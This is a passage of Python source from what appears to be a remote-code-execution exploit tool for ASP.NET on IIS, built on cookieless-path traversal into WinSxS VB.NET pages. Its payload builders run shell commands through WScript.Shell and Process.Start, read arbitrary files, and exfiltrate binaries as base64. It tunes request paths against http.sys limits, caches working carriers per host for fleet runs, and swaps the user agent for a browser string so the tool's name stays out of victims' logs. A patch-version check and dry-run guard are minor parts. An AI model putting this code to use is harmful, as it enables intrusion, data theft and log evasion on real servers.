    override = getattr(args, "iis_version", None) if args else None
    if override:
        token = iis_from_server(override) or override
        cov = coverage_for_iis(token)
        print()
        if cov is None:
            print("--iis-version %s: no netfx- generation mapping; coverage=unknown"
                  " (the OS is not guessed from a System.Web.dll version -- that"
                  " follows the .NET branch, not the OS build)" % token)
        else:
            print("--iis-version %s -> %s, required netfx- %s: %s%s"
                  % (token, cov["os"], cov["netfx_build"],
                     "HELD (" + ", ".join(cov["held_versions"]) + ")"
                     if cov["held"] else "MISSING",
                     ("; caveat: " + cov["caveat"]) if cov["caveat"] else ""))
    return 1 if missing else 0


# --------------------------------------------------------------------------- #
# Reliability layer #
# --------------------------------------------------------------------------- #
# A persistent per-host profile caches the WinSxS name that worked, the scheme,
# and (after a --harvest) the exact aspnet_webadmin names present on the box.
# Retrying is essential here: several targets sit behind load balancers and
# return 500 / drop the TLS handshake for a fraction of requests.
PROFILES_PATH = os.path.join(os.path.dirname(os.path.abspath(__file__)), "profiles.json")

# Command that lists the webadmin directories actually present on the host, so
# we can stop guessing names once a host is confirmed.
HARVEST_CMD = "cmd /c dir /b C:\\Windows\\WinSxS\\*aspnet_webadmin*"
HARVEST_CMD_DIR = "C:\\Windows\\WinSxS\\*aspnet_webadmin*"   # used by --contrib-carriers
HARVEST_RE = re.compile(
    rb"(?:amd64|x86)_netfx4?-aspnet_webadmin_b03f5f7f11d50a3a_[0-9][A-Za-z0-9_.]*")

# http.sys default UrlSegmentMaxLength; the decoded injected segment must stay
# at or below this or the request is rejected with 400 before ASP.NET sees it.
SEG_BUDGET = 252

# --------------------------------------------------------------------------- #
# pad / split delivery knobs #
# --------------------------------------------------------------------------- #
# Searchlight writeup (2026-12-09): the path checked by
# FileUtil.IsSuspiciousPhysicalPath is the concatenation of the webroot and the
# request path; "C:\inetpub\wwwroot itself is 18 characters ... if the webroot
# is a really long path ..., the concatenation of the root and path will reach
# 260 characters much sooner, leaving more breathing room for the traversal."
# The 's'*42 pad segment after default.aspx is the only free-length component
# of the universal path, so it shrinks 1:1 with the webroot length:
# pad(webroot_len) = max(0, 42 - (webroot_len - 18))
# (the pad segment is omitted entirely at pad 0). The previous revisions varied
# only the '...' count (--dots) and never the pad; --pad / --pad-auto /
# --webroot-len expose it explicitly.
DEFAULT_PAD = 42 # the known-good earlier pad
DEFAULT_WEBROOT_LEN = 18 # len(r"C:\inetpub\wwwroot")

# --webroot-preset: known app webroots mapped to the pad math above.
# Only `default` is LIVE-CALIBRATED (the pad bisection on the
# genuine-404 host measured pad 42 exactly at webroot-len 18: pads 0-41 were
# rejected, 42 and 60 passed -- so the formula and the shipped default agree
# where they can be compared). owa/rdweb/wsus are ESTIMATES pending live
# calibration: exact counts of the canonical physical paths, never probed.
WEBROOT_PRESETS = {
    "default": (18,
                "C:\\inetpub\\wwwroot (len 18, LIVE-CALIBRATED: pad 42 proven)"),
    "owa": (74,
            "C:\\Program Files\\Microsoft\\Exchange Server\\V15\\FrontEnd\\"
            "HttpProxy\\owa\\auth (len 74, exact count, matches the Searchlight "
            "writeup's ~74; ESTIMATE pending live calibration)"),
    "rdweb": (26,
              "C:\\Windows\\Web\\RDWeb\\Pages (len 26; ESTIMATE pending live "
              "calibration -- the Huntress m15.dll campaign targets exactly "
              "this app class)"),
    "wsus": (61,
             "C:\\Program Files\\Update Services\\WebServices\\ClientWebService "
             "(len 61; ESTIMATE pending live calibration; sibling sub-webs "
             "ReportingWebService len 64, Selfupdate len 55)"),
}

# q99266 / cssxn iis2shell multi-segment split : payloads that exceed the
# per-segment bound ride the path as several <=SPLIT_SEG_MAX-char segments.
# 240 stays under both the ~252 measured http.sys segment budget and the 247/255
# target values the public implementations use.
SPLIT_SEG_MAX = 240

# --------------------------------------------------------------------------- #
# Dec-2026 .NET Framework fix: on-disk System.Web.dll FileVersion matrix #
# --------------------------------------------------------------------------- #
# Fixed-build matrix per the Korean KISA/KrCERT advisory (nttId 73307,
# 2026-12-09). The fix ships new Framework builds, so a build >= the fixed build
# on its branch is PATCHED; an older build on a listed branch (or any 4.7.x below
# 4.7.4152.0) is UNPATCHED. A branch the matrix does not list (e.g. 4.6.2) has no
# known fixed build -> report UNKNOWN, but note it still runs the vulnerable
# pipeline and is exploitable.
# The .NET 3.5 (2.0.50727.x) fixed revision is PER WINDOWS VERSION: the same build
# is fixed on one OS and still vulnerable on another. Scoring every host against the
# lowest value (.8990) reports PATCHED on newer OSes where the fix is .9077 or .9192
# -- under-reporting vulnerability, which is the dangerous direction. Source: the
# MSRC advisory's per-KB fixed-build table (mirrored at nemesiis.org).
_35_FIX_BY_OS = {
    14393: 8990,    # Server 2016 / Windows 10 1607
    17763: 9077,    # Server 2019 / Windows 10 1809
    19044: 9192, 19045: 9192,                            # Windows 10 21H2 / 22H2
    20348: 9192, 26100: 9192, 26200: 9192,               # Server 2022 / 2025, Win11
    26300: 9192, 28000: 9192,                            # Win11 26H2 / 26H1
    22621: 9192, 22631: 9192,                            # Win11 22H2 / 23H2
}
FIXED_3_5 = (2, 0, 50727, 8990) # branch floor; the exact value depends on the OS # 3.5 branch fixes 2.0.50727.8990 / .9077 / .9192
FIXED_4_7 = (4, 7, 4152, 0) # 4.7 / 4.7.1 / 4.7.2 branch fixed build
FIXED_4_8 = (4, 8, 4813, 0) # 4.8 branch fixed build (KB5137287)
FIXED_4_8_1 = (4, 8, 9366, 0) # 4.8.1 branch fixed build
# Windows 11 26H2 / Server 2025 26H2 4.8.1 servicing branch. MSRC Security Update
# Guide (affectedProduct?$filter=cveNumber eq 'CVE-2026-142748') reports
# KB5137299 with fixedBuildNumber 4.8.10011.0 (and 3.5 2.0.50727.9192 on the same
# KB). This is the only platform whose 4.8.x
# build is 4.8.10011.x rather than 4.8.9366.0.
FIXED_4_8_10011 = (4, 8, 10011, 0)
_VER_RE = re.compile(r"\b(\d{1,2})\.(\d{1,6})\.(\d{1,6})\.(\d{1,6})\b")
# OSBUILD is emitted as a bare token, then the build number on the next line.
_OSBUILD_RE = re.compile(r"OSBUILD\s*\r?\n\s*(\d+)")

# Reads the FileVersion of both the 64-bit and 32-bit System.Web.dll. PowerShell
# is used because the wmic path needs a `where "name='...'"` clause that cmd.exe
# strips of its quotes (live-tested: wmic -> "Invalid query"). No embedded ASCII
# double quotes are used, so cmd.exe passes the argument through intact.
PATCH_CMD = (
    # Quote-free ON PURPOSE. An earlier revision used single quotes ('OSBUILD=' and
    # quoted paths) and a foreach(){...} block; on a live host that produced a 500 on
    # the read-back and no output at all. This command is itself embedded in the
    # injected payload, so shell/quoting layers compose badly. Paths here contain no
    # spaces, so no quoting is needed; OSBUILD is emitted as a bare token followed by
    # the build number on the next line, which needs no quotes either.
    #
    # Reads BOTH runtime branches: the 3.5 fix ships in v2.0.50727\System.Web.dll and
    # the 4.x fix in v4.0.30319. The OS build is emitted because the 3.5 fixed
    # revision differs per Windows version (see _35_FIX_BY_OS).
    "powershell -nop -c "
    "Write-Output OSBUILD;"
    "(Get-CimInstance Win32_OperatingSystem).BuildNumber;"
    "(Get-Item C:\\Windows\\Microsoft.NET\\Framework64\\v2.0.50727\\System.Web.dll)"
    ".VersionInfo.FileVersion;"
    "(Get-Item C:\\Windows\\Microsoft.NET\\Framework\\v2.0.50727\\System.Web.dll)"
    ".VersionInfo.FileVersion;"
    "(Get-Item C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\System.Web.dll)"
    ".VersionInfo.FileVersion;"
    "(Get-Item C:\\Windows\\Microsoft.NET\\Framework\\v4.0.30319\\System.Web.dll)"
    ".VersionInfo.FileVersion"
)
PATCH_OUT_DEFAULT = "C:\\Windows\\Temp\\nrs_ver.txt"

# The WinSxS carrier install-method caveat (static documentation only; no probe).
CARRIER_NOTE = (
    "WinSxS carrier default.aspx: ISO/install.wim installs ship a ~1644-byte DCS blob "
    "(header DCS\\x01, no language) -> compiles as VB.NET and is usable; .NET offline "
    "(NDP48.exe) installs ship a ~4349-byte plaintext -> NOT usable as a VB carrier"
)


def load_profiles():
    try:
        with open(PROFILES_PATH) as fh:
            return json.load(fh)
    except (OSError, ValueError):
        return {}


def save_profile(host, **fields):
    data = load_profiles()
    prof = data.setdefault(host.strip(), {})
    prof.update(fields)
    prof["updated"] = time.strftime("%Y-%m-%dT%H:%M:%S")
    tmp = PROFILES_PATH + ".tmp"
    with open(tmp, "w") as fh:
        json.dump(data, fh, indent=2, sort_keys=True)
    os.replace(tmp, PROFILES_PATH)
    return prof


def profile_for(host):
    return load_profiles().get(host.strip()) or {}


# --------------------------------------------------------------------------- #
# negative cache (per-host record of carriers already tried and missed) #
# --------------------------------------------------------------------------- #
# Profile schema extension (backward compatible -- old winner-only entries load
# and work unchanged):
#
# "<target>": {
# "winsxs": "...", "scheme": "https", "marker": "...", (existing fields)
# "miss": {
# "https|192.0.2.10": { # <- cache key (scheme | vhost)
# "x86_netfx4-aspnet_webadmin_..._4.0.15806.0_none_ef6ed2fb18694515": "404@8",
# ...
# }
# },
# "updated": "..."
# }
#
# CACHE KEY DESIGN (stable, documented):
# "<url-scheme>|<effective-vhost>", both lowercase, where the effective vhost
# is the Host header AS SENT ON THE WIRE: --host-header wins over the URL
# netloc, and the URL netloc (incl. port) is used when no override is given.
# Rationale: a Host:-bound site (an IP that answers only as a particular
# vhost) serves completely different content than the
# bare IP, and http vs https is a different listener -- misses are only
# interchangeable within one (scheme, vhost) pair, so the record is keyed by
# exactly that pair. The winner/marker fields above stay keyed by the raw
# target string, exactly as before (backward compatibility).
#
# VALUE FORMAT: "<http-status>@<depths-tried>" e.g. "404@8" or "403@8,12".
# Depth-aware on purpose: a wrong name 404s at every depth, but a DEEP webroot
# can make a carrier miss at depth 8 while depth 16 would reach it, so a miss
# is only skipped for the depths actually tried and hard-failed. A bare
# "<status>" value (no '@') carries no depth information and is never used to
# skip (safe forward/backward compatibility).
#
# ONLY HARD 4xx MISSES ARE CACHED. Soft fails (5xx, no-response, transport
# error -- is_soft_fail()) are transient behind LBs by this PoC's own model,
# and a 200-without-marker can be an LB flip to a non-vulnerable backend, so
# neither is ever recorded as a miss (no false negatives from caching).
def cache_key_for(target, host_header=None):
    """Stable negative-cache key: '<scheme>|<vhost>' (see block comment above)."""
    parts = urlsplit(target if "://" in target else "http://" + (target or ""))
    scheme = (parts.scheme or "http").lower()
    vhost = (host_header or parts.netloc or "").lower()
    if "@" in vhost:
        vhost = vhost.rpartition("@")[2] # strip userinfo (never expected)
    return "%s|%s" % (scheme, vhost)


def _parse_miss_value(value):
    """'404@8,12' -> ('404', {8, 12}); '404' -> ('404', set()); junk -> (None, set())."""
    if not isinstance(value, str) or not value:
        return None, set()
    status, _, depths_part = value.partition("@")
    depths = set()
    if depths_part:
        for piece in depths_part.split(","):
            try:
                depths.add(int(piece.strip(), 10))
            except ValueError:
                pass
    return status, depths


def miss_status(status):
    """The 4xx code of a HARD miss ('404'), else None (soft fails / 200s are
    never cached -- see the block comment above)."""
    m = re.search(r"\b([1-5]\d{2})\b", status or "")
    if m and m.group(1)[0:1] == "4":
        return m.group(1)
    return None


def miss_map_for(target, host_header=None):
    """{name: miss-value} recorded for this (scheme, vhost) pair, or {}."""
    prof = profile_for(target)
    miss = prof.get("miss")
    if not isinstance(miss, dict):
        return {}
    got = miss.get(cache_key_for(target, host_header))
    return got if isinstance(got, dict) else {}


def missed_depths(miss_map, name):
    """Depths at which `name` is recorded as a hard miss (possibly empty)."""
    if not name:
        return set()
    _status, depths = _parse_miss_value(miss_map.get(name))
    return depths


def filter_cached_misses(names, miss_map, depths, winner=None):
    """Split `names` into (kept, skipped_names). A name is skipped when every
    requested depth is already a recorded hard miss for it. The cached winner
    is never skipped. Used by run_check / _fleet_one_ex; also unit-callable."""
    depths = set(depths)
    kept, skipped = [], []
    for n in names:
        if (n and n != winner and depths
                and depths <= missed_depths(miss_map, n)):
            skipped.append(n)
            continue
        kept.append(n)
    return kept, skipped


def record_miss(target, name, status, depths, host_header=None):
    """Record one hard carrier miss in the per-host profile (merged with any
    previous record: depths are unioned, the newest hard status kept). Only 4xx
    statuses are recorded; only when name is a real WinSxS name. Returns True
    when a record was written. Thread-safe: --fleet workers share the lock."""
    global _PROFILE_LOCK
    code = miss_status(status)
    if not code or not name or not depths:
        return False
    if _PROFILE_LOCK is None:
        import threading
        _PROFILE_LOCK = threading.Lock()
    merged_depths = set(int(d) for d in depths)
    with _PROFILE_LOCK:
        data = load_profiles()
        prof = data.setdefault(target.strip(), {})
        miss = prof.setdefault("miss", {})
        key_map = miss.setdefault(cache_key_for(target, host_header), {})
        old_status, old_depths = _parse_miss_value(key_map.get(name))
        key_map[name] = "%s@%s" % (code, ",".join(
            str(d) for d in sorted(merged_depths | old_depths)))
        prof["updated"] = time.strftime("%Y-%m-%dT%H:%M:%S")
        tmp = PROFILES_PATH + ".tmp"
        with open(tmp, "w") as fh:
            json.dump(data, fh, indent=2, sort_keys=True)
        os.replace(tmp, PROFILES_PATH)
    return True


# --------------------------------------------------------------------------- #
# request accounting (--stats) #
# --------------------------------------------------------------------------- #
STATS = {"requests_sent": 0, "carriers_tried": 0,
         "cached_miss_skipped": 0, "cached_depth_skipped": 0}
_STATS_LOCK = None
_PROFILE_LOCK = None


def _stat_inc(key, n=1):
    global _STATS_LOCK
    if _STATS_LOCK is None:
        import threading
        _STATS_LOCK = threading.Lock()
    with _STATS_LOCK:
        STATS[key] = STATS.get(key, 0) + n


def stats_reset():
    for k in STATS:
        STATS[k] = 0


def stats_dict(args, found_name=None):
    """The --stats accounting for one run: wire requests (incl. transport
    retries), carriers actually probed, depths requested, cache reuse."""
    winner = None
    if getattr(args, "target", None):
        winner = profile_for(args.target).get("winsxs")
    carriers = STATS.get("carriers_tried", 0)
    return {
        "requests_sent": STATS.get("requests_sent", 0),
        "carriers_tried": carriers,
        "new_carriers": carriers - (1 if found_name and winner == found_name else 0),
        "depths": dots_values(args),
        "cache_winner": bool(found_name and winner == found_name),
        "cached_miss_skipped": STATS.get("cached_miss_skipped", 0),
        "cached_depth_skipped": STATS.get("cached_depth_skipped", 0),
    }


def print_stats(args, found_name=None):
    d = stats_dict(args, found_name)
    print("STATS requests_sent=%d carriers_tried=%d new_carriers=%d depths=%s "
          "cache_winner=%s cached_miss_skipped=%d cached_depth_skipped=%d"
          % (d["requests_sent"], d["carriers_tried"], d["new_carriers"],
             ",".join(str(x) for x in d["depths"]),
             "true" if d["cache_winner"] else "false",
             d["cached_miss_skipped"], d["cached_depth_skipped"]))
    return d


def order_names(host, explicit=None):
    """WinSxS names to try, cached-first, de-duplicated, explicit overrides all."""
    if explicit:
        return list(explicit)
    names, seen = [], set()
    prof = profile_for(host)
    for n in ([prof["winsxs"]] if prof.get("winsxs") else []) + (prof.get("names") or []) + list(WINSXS_DIRS):
        if n and n not in seen:
            seen.add(n)
            names.append(n)
    return names


def prefer_names(names, current):
    """Pick the best default name out of a harvested set: keep the one that worked,
    else prefer a 32-bit netfx4 webadmin (the classic in-box copy)."""
    if current in names:
        return current
    for prefix in ("x86_netfx4-", "amd64_netfx4-"):
        for n in names:
            if n.startswith(prefix):
                return n
    return names[0]


def order_by_arch(names, arch):
    """Stable re-order so names for the requested architecture are tried first.
    On 64-bit Windows the default app pool is amd64, so --arch amd64 avoids
    burning requests on x86-only names when the build is otherwise unknown.
    --arch arm64 is also accepted (moves arm64 first; triage keeps arm64
    only when explicitly requested this way)."""
    if arch not in ("amd64", "x86", "arm64"):
        return names
    pref = arch + "_"
    return [n for n in names if n.startswith(pref)] + \
           [n for n in names if not n.startswith(pref)]


def seg_len(path):
    """Decoded length of the injected segment (the part http.sys measures)."""
    marker = "/(X(A))/"
    rest = path.split(marker, 1)[1] if marker in path else path
    sep = "/" + TRAVERSAL
    return len(unquote(rest.split(sep, 1)[0] if sep in rest else rest))


def seg_len_body(body):
    """Decoded length of the injected VB itself (encoding-agnostic)."""
    return len(unquote(LS.join(body)))


# A decoded char that corrupts the traversal inside the injected segment:
# '+' reaches IIS as a space, '/' adds a segment, '\' is a path separator.
_FORBIDDEN_SEGMENT = "\\/+"


def segment_problem(body):
    """First decoded char in the injected segment that would break the traversal
    (+ -> space, / -> extra segment, \\ -> separator), or None. The VB preprocessor
    '#' and the smuggled ':' are fine and not flagged."""
    for ch in unquote(LS.join(body)):
        if ch in _FORBIDDEN_SEGMENT:
            return ch
    return None


def split_body_segments(body, seg_max=SPLIT_SEG_MAX):
    """Multi-segment payload split (the published `cssxn` iis2shell form): pack the
    injected VB into path segments of at most `seg_max` DECODED chars each,
    "segment tail closed with a ' comment,
    next segment starting with U+2028", so a payload that exceeds the http.sys
    per-segment bound still rides the request path.

    Statement-safe: chunks are cut on statement (element) boundaries -- a U+2028
    mid-statement would be a VB syntax error -- and only a single statement too
    long for a whole segment is hard-cut (a documented limitation: such a cut
    can break VB line syntax exactly like an over-long single segment would
    have failed wholesale).

    Wire shape (n > 1):
        /(:...chunk1)'/ %E2%80%A8(chunk2)'/ ... %E2%80%A8(chunkN'nonce)/...
    - segment 1 keeps the smuggled ':' pragma close at its head and gains a
      trailing ' comment that disposes of the '/' separator;
    - every continuation segment starts with U+2028 (a legal filename char =
      the VB newline) and, except the last, ends with ' (comment);
    - the final segment keeps the existing '<nonce> trailing comment, which
      swallows the traversal tail.
    Traversal depth scales with the segment count per the q99266 formula
    (dots += n-1, backslash tail += 2(n-1); reduces to the fixed dots/dots+6 at
    n=1) -- applied by the caller, which also owns the request path.

    Returns the list of encoded segment strings. n == 1 returns
    [LS.join(body)] verbatim: byte-identical to the the earlier single-segment
    form, so --split on a payload that already fits changes nothing."""
    joined = LS.join(body)
    if len(unquote(joined)) <= seg_max:
        return [joined]
    # Decoded per-segment overheads: leading segment reserves 1 char for its
    # trailing ' comment; continuations reserve 2 (leading U+2028 + trailing ');
    # the final segment keeps its own '<nonce> comment and needs no extra tail.
    texts = [unquote(el) for el in body]
    chunks, cur, cur_len = [], [], 0
    for text in texts:
        while True:
            cap = (seg_max - 1) if not chunks else (seg_max - 2)
            sep = 1 if cur else 0 # LS join inside the chunk
            if cur_len + sep + len(text) <= cap:
                cur.append(text)
                cur_len += sep + len(text)
                break
            if cur:                        # close this chunk, keep packing
                chunks.append(cur)
                cur, cur_len = [], 0
                continue
            # first statement of a fresh chunk is itself too long: hard-cut it
            cur.append(text[:cap])
            cur_len = cap
            text = text[cap:]
            chunks.append(cur)
            cur, cur_len = [], 0
            if not text:
                break
    if cur:
        chunks.append(cur)
    segs = []
    for i, ch in enumerate(chunks):
        enc = LS.join(_q(t) for t in ch)
        if i:
            enc = LS + enc # continuation starts with U+2028
        if i < len(chunks) - 1:
            enc += "'" # tail comment disposes of the '/' separator
        segs.append(enc)
    if len(segs) > 1 and not chunks[-1][-1].startswith("'"):
        # body without the standard '<nonce> tail comment: add a bare ' so the
        # traversal tail cannot leak into VB source (never hit by our builders)
        segs[-1] += "'"
    return segs


def path_universal(winsxs_dir, body, uniq="", target_rel=None, base_path="/", dots=8,
                   pad=DEFAULT_PAD, split=False, seg_max=SPLIT_SEG_MAX):
    """Cookieless token, smuggled colon, '...' traversal to a WinSxS VB.NET page.
    The injected Shared Sub New runs before ASP.NET raises its "leading .." error.
    uniq: fixed-length random padding that changes the virtual path each request
    (Shared Sub New compiles to .cctor, which runs once per compilation unit).
    base_path: application virtual directory holding the page (e.g. /owa/auth for
    an Exchange OWA sub-application); the traversal depth is measured from there.
    dots: number of '...' parent segments; must be >= the directory depth from the
    app's physical root back to C:\\ (a deep webroot needs more).
    target_rel: if set, use this path under C:\\Windows instead of the WinSxS tail
    (deterministic alternative, e.g. the uncompressed ASP.NETWebAdminFiles).
    pad : length of the 's' pad segment after default.aspx (default 42,
    the known-good value); 0 omits the segment. Scales 1:1 from the webroot
    length via --pad-auto/--webroot-len (Searchlight webroot math, see
    DEFAULT_PAD above); --pad N sets it directly.
    split/seg_max : force the q99266 multi-segment form (payloads over the
    http.sys per-segment bound). n == 1 stays byte-identical to the single-
    segment form; n > 1 scales dots += n-1 and the backslash tail += 2(n-1)."""
    problem = segment_problem(body)
    if problem:
        raise ValueError(
            "injected segment contains %r, which breaks the traversal "
            "(build it with Chr() or use '&' instead of '+')" % problem)
    tail = ("/Windows/" + target_rel) if target_rel else (
        "/Windows/WinSxS/" + winsxs_dir + "/default.aspx")
    if split:
        segs = split_body_segments(body, seg_max)
        n = len(segs)
        dots_eff = dots + (n - 1) # q99266: dots = 2 + len(segments) + 3
        depth = dots_eff + 6 + (n - 1) # q99266: k = len(segments) + dots + 5
        inject = "/".join(segs) # (both reduce to the fixed values at n=1)
    else:
        dots_eff, depth = dots, dots + 6 # 14 at the default dots=8 (known-good)
        inject = LS.join(body)
    pad_part = ("/" + "s" * pad) if pad > 0 else ""
    # NB: build_body already ends the injected VB with a trailing comment ('<nonce>),
    # so no uniquer is prepended here -- the smuggled ':' must stay immediately after
    # the cookieless token /(X(A))/:.
    return (
        base_path.rstrip("/") + "/(X(A))/" + inject
        + ("/" + TRAVERSAL) * dots_eff + tail
        + pad_part + "/..?" + BACKSLASH * depth + "?x"
    )


def path_simple(page, body, pad=None):
    """Simpler variant (cssxn): inject straight into a real VB .aspx page's
    #ExternalSource via a '..%20/' traversal -- no WinSxS directory name needed.
    The 'A'*pad shim pushes the request past the length at which path validation
    is skipped (cssxn pads the decoded injection to a fixed 242 chars)."""
    inject = LS.join(list(body))
    if pad is None:
        pad = max(0, 242 - len(unquote(inject)))
    prefix, _, last = page.rpartition("/")
    return prefix + "/" + ("A" * pad) + inject + "/..%20/" + (last or page)


def build_body_simple(nonce, cmd=None, header_cmd=False, proc=False):
    """Payload for the SIMPLER variant (cssxn): close the #ExternalSource string,
    emit the VB statement(s), then a comment that swallows the traversal tail.
    No '#If/Shared Sub New' frame -- that frame is only needed for the WinSxS page."""
    if cmd and proc:
        s = _q("Diagnostics.Process.Start(HttpContext.Current.Request.Headers(") + _lit("X") \
            + _q("),HttpContext.Current.Request.Headers(") + _lit("Y") + _q("))")
    elif cmd and header_cmd:
        s = _q("HttpContext.Current.Response.Write(Microsoft.VisualBasic.CreateObject(") \
            + _lit("WScript.Shell") + _q(").Exec(HttpContext.Current.Request.Headers(") \
            + _lit("X") + _q(")).StdOut.ReadAll)")
    elif cmd:
        s = _q("HttpContext.Current.Response.Write(Microsoft.VisualBasic.CreateObject(") \
            + _lit("WScript.Shell") + _q(").Exec(Chr(47)&") + _lit("c " + cmd) + _q(").StdOut.ReadAll)")
    else:
        # Write marker + hostname via string concatenation, so the payload text that a
        # host might ECHO carries `NEMESIIS-RCE:"` and never `NEMESIIS-RCE:<token>`.
        # v0.0.14 tightened the detector but left this builder emitting a colon-less
        # marker, so --simple could never report a hit on a host it had just exploited.
        s = (_q("HttpContext.Current.Response.Write(") + _lit("NEMESIIS-RCE:")
             + _q(" & System.Environment.MachineName)"))
    return [":" + RQ + ",1)", s, "'" + nonce]


def _io_frame(nonce, statements, marker="NEMESIIS-RCE:"):
    """Common frame for the in-band IO payloads (no COM, no process): marker first,
    then the given VB statements, then flush/End/Sub R. statements is a list of
    already-encoded source fragments (interleave _lit() for string literals).
    marker can be shortened for payloads close to a host's http.sys segment ceiling."""
    return [
        ":" + RQ + ",1)",
        _q("#If P=0"),
        _q("End Sub"),
        _q("Shared Sub New"),
        _q("Dim r=HttpContext.Current.Response"),
        _q("r.Write(") + _lit(marker) + _q(")"),
    ] + statements + [
        _q("r.Flush"),
        _q("r.End"),
        _q("End Sub"),
        _q("Sub R(__ctrl)"),
        _q("#Const P=1"),
        _q("#EndIf"),
        "'" + nonce,
    ]


def build_body_read(nonce):
    """In-band file read: reflects the file named by the F request header. Pure
    System.IO, so it works where COM and process execution are sandboxed (Medium
    trust) -- the practical replacement for `type` on a locked-down host."""
    stmt = _q("r.Write(System.IO.File.ReadAllText(HttpContext.Current.Request.Headers(") \
        + _lit("F") + _q(")))")
    return _io_frame(nonce, [stmt])


def build_body_native(nonce, op, path=None):
    """Info without spawning a process (works under Medium trust):
    whoami = DOMAIN\\user@machine; os = OS/CLR version; dir = entries under --path;
    tcp = connect test to HOST:PORT given in --path (writes 'T:O' when reachable,
    'T:' alone when refused/filtered)."""
    if op == "whoami":
        statements = [_q(
            "r.Write(System.Security.Principal.WindowsIdentity.GetCurrent().Name)")]
    elif op == "os":
        statements = [_q("r.Write(System.Environment.OSVersion.VersionString)")]
    elif op == "tcp":
        # Short marker; no 'On Error Resume Next' (it does not fit some hosts' ~246-char
        # segment ceiling). A refused/filtered connect throws before r.Flush, so the
        # response carries no marker: 'T:O' = reachable, anything else = not reachable.
        host, _, port = (path or "").partition(":")
        statements = [
            _q("Dim c=New Net.Sockets.TcpClient(") + _lit(host) + _q(",")
            + (port or "0") + _q(")"),
            _q("r.Write(If(c.Connected,") + _lit("O") + _q(",") + _lit("N") + _q("))"),
        ]
        return _io_frame(nonce, statements, marker="T:")
    elif op == "dirs":  # subdirectories under --path (short IO. alias keeps it in budget)
        statements = [_q(
            "r.Write(Join(IO.Directory.GetDirectories(HttpContext.Current.Request.Headers(")
            + _lit("F") + _q("),Chr(10))))")]
    else:  # dir -- VB Join() + GetFiles keeps this under the segment budget
        statements = [_q(
            "r.Write(Join(System.IO.Directory.GetFiles(HttpContext.Current.Request.Headers(")
            + _lit("F") + _q(")),Chr(10)))")]
    return _io_frame(nonce, statements)


def build_body_download(nonce):
    """Exfil a binary file in-band as base64 (no COM, no process): the whole file is
    read, base64-encoded and reflected. Pure System.IO, so it works on a sandboxed host
    where only file access survives. `Convert`/`IO` are the default-imported short names
    (System / System.IO); the full `System.` prefixes push this over some hosts' http.sys
    segment ceiling (some hosts top out near ~246 decoded), so they are omitted."""
    stmt = _q(
        "r.Write(Convert.ToBase64String(IO.File.ReadAllBytes("
        "HttpContext.Current.Request.Headers(") + _lit("F") + _q("))))")
    return _io_frame(nonce, [stmt], marker="NRS:")


# Characters that cannot ride inside the injected path segment (build_body_sidestep):
# '/' and '\\' break the traversal, '?' starts the query, and "<>|" are not legal
# Windows filename characters (they make the physical path unresolvable -> 404).
_SIDESTEP_UNSAFE = '/\\"<>|%?'


def build_body_sidestep(nonce, cmd, out="o"):
    """Compact SINGLE-REQUEST in-band execution body (--sidestep).

    The injected VB runs `cmd /c <cmd> > %TEMP%\\<out>` synchronously via
    Microsoft.VisualBasic.Interaction.Shell(...,0,True) and reflects the file in the
    same response -- no second request, no read-back round trip. Kept under the
    host's http.sys UrlSegmentMaxLength budget (~254 decoded): `/` is emitted as
    Chr(47), `>` as Chr(62), and the temp path comes from IO.Path.GetTempPath()
    (trailing backslash), so no literal `/`, `\\` or Windows-invalid char appears in
    the injected segment. `cmd` is embedded, so build_body_sidestep rejects any
    command that would corrupt the segment (see _SIDESTEP_UNSAFE)."""
    bad = sorted({c for c in cmd if c in _SIDESTEP_UNSAFE})
    if bad:
        raise ValueError("command contains %r, which cannot ride in the injected path "
                         "segment (use the two-request --exec path)" % "".join(bad))
    statements = [
        _q("Dim f=IO.Path.GetTempPath()&") + _lit(out),
        _q("Shell(") + _lit("cmd ") + _q("&Chr(47)&") + _lit("c " + cmd + " ")
        + _q("&Chr(62)&") + _lit(" ") + _q("&f,0,True)"),
        _q("r.Write(IO.File.ReadAllText(f))"),
    ]
    return _sidestep_frame(nonce, statements)


def _sidestep_frame(nonce, statements):
    """Like _io_frame but no marker and no r.Flush: the reflected command output is
    the confirmation, and dropping both keeps the payload under the segment budget
    (r.End flushes the response)."""
    return [
        ":" + RQ + ",1)",
        _q("#If P=0"),
        _q("End Sub"),
        _q("Shared Sub New"),
        _q("Dim r=HttpContext.Current.Response"),
    ] + statements + [
        _q("r.End"),
        _q("End Sub"),
        _q("Sub R(__ctrl)"),
        _q("#Const P=1"),
        _q("#EndIf"),
        "'" + nonce,
    ]


PROXY = None          # (host, port) when --proxy is given; None = direct

# Sent as the User-Agent on every request. Previously the literal string
# "a tool-identifying string", which named the tool in every client's IIS log --
# trivially greppable, and identical to the published default, so any user of this
# tool produced indistinguishable traffic. Override with --user-agent.
USER_AGENT = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"


def build_request(target, path, extra_headers=None, host_header=None):
    parts = urlsplit(target)
    if parts.scheme not in ("http", "https") or not parts.hostname:
        raise SystemExit("target must be an http(s) URL")
    tls = parts.scheme == "https"
    # Through a proxy, a plain-HTTP request carries the absolute URI; an HTTPS one
    # still carries the relative path, because the tunnel is opened with CONNECT
    # before the request is sent. Only proxying changes these bytes -- the default
    # path is untouched, which is what keeps the frozen digests valid.
    if PROXY and not tls:
        request_target = "%s://%s%s" % (parts.scheme, host_header or parts.netloc, path)
    else:
        request_target = path
    lines = [
        "GET " + request_target + " HTTP/1.1",
        "Host: " + (host_header or parts.netloc),
        "User-Agent: " + USER_AGENT,
        "Accept: */*",
        "Connection: close",
    ] + list(extra_headers or [])
    request = ("\r\n".join(lines) + "\r\n\r\n").encode("latin-1")
    return parts.hostname, parts.port or (443 if tls else 80), tls, request


DRY_RUN = False

try:                                    # version shown by --version
    from . import __version__ as _PKG_VERSION
except Exception:                       # pragma: no cover - standalone use
    _PKG_VERSION = "unknown"


class DryRunBlocked(Exception):
    """Raised by :func:`send` when ``--dry-run`` is set.

    ``--dry-run`` must mean *no socket is opened on any code path*. Guarding at
    the single send chokepoint is the only way to guarantee that: individual
    modes cannot be trusted to remember to check the flag, and one that forgets
    would send live exploit traffic while the operator believes nothing left the
    machine. The entry point catches this and reports what *would* have been sent.
    """

    def __init__(self, host, port, request, via=None):
        self.host = host
        self.port = port
        self.request = request
        self.via = via
        where = "via proxy %s:%s" % via if via else "to %s:%s" % (host, port)
        super().__init__("connection %s suppressed" % where)


